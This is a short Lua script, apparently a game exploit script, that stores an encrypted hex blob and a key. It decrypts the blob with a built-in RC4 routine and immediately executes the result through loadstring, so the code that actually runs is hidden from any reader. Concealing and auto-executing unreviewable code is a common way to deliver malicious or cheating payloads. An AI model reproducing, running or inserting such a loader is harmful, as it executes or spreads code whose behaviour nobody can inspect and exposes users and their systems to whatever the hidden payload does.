--[[ ⚓ El Capitan on top ]]
local k="4d840ae3e0591f5ac483367157501d4dc0d31875aafcdf6c18ca75e13d73f35d"
local d="f6721743ac1f366ec151e0f40ae9f692472f5190e5026d045dd8c46a3864a71071d798e48a784e7839efa52f793b1c7328ab9e302ad5d449c2d8fad6af78822a92a10fd56681165210f7da89e8f83ea6180a4187300859d7bacd01d04e6ed268b53fcce8f81996f5ac3ca8ccd0e2d2fb567926989c5d0a2cab097e4105258125c8e9f0be61d3b9ea91b89d361c675d7af7143d28e541059df9e9591091e542e1e076578442cbbd1c9371f0909eb76603d59e56acc516ce42ae93f569b3936ff54c18344ab8ecb9287da1a47889b19b2b9c7f9add278e5a434e65ecc5bbb470cbd32855d978c40b4f4e55f03ef2a7f158599991f81e2307cd88172fd2b603b6757b03a1f5fb3d8a02afaad1e769c6606bb0d8196e6c3fec138d81be1c36c75952782a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
